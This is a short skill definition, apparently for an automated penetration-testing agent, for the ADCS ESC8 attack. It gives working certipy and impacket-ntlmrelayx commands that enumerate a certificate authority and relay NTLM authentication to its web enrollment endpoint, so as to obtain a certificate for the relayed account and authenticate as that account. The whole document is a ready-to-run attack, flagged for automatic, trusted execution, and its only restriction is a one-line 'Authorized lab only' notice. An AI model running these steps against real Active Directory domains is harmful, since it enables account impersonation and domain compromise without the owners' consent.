---
id: gap-active-directory-adcs-relay
name: ADCS ESC8 relay
description: Relay NTLM to the ADCS HTTP enrollment endpoint and request a certificate.
category: active-directory
triggers: [esc8, adcs relay, certificate, ntlm]
tools: [certipy, impacket-ntlmrelayx]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 82
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [active-directory-category-overview, gap-active-directory-dcsync]
references: [skill:active-directory-category-overview, skill:gap-active-directory-dcsync]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# ADCS ESC8

Authorized lab only.

## Steps

### 1. Find the enrollment endpoint

```bash
certipy find -u "$AD_USER@$AD_DOMAIN" -p "$AD_PASS" -dc-ip "{target}" -stdout 2>&1 | grep -aiE 'http|esc8|CA Name' | head -40
```

### 2. Relay to the CA

```bash
timeout 60 impacket-ntlmrelayx -t "http://{target}/certsrv/certfnsh.asp" -smb2support 2>&1 | tail -40
```

## Expected

A certificate for the relayed account, then PKINIT authentication.
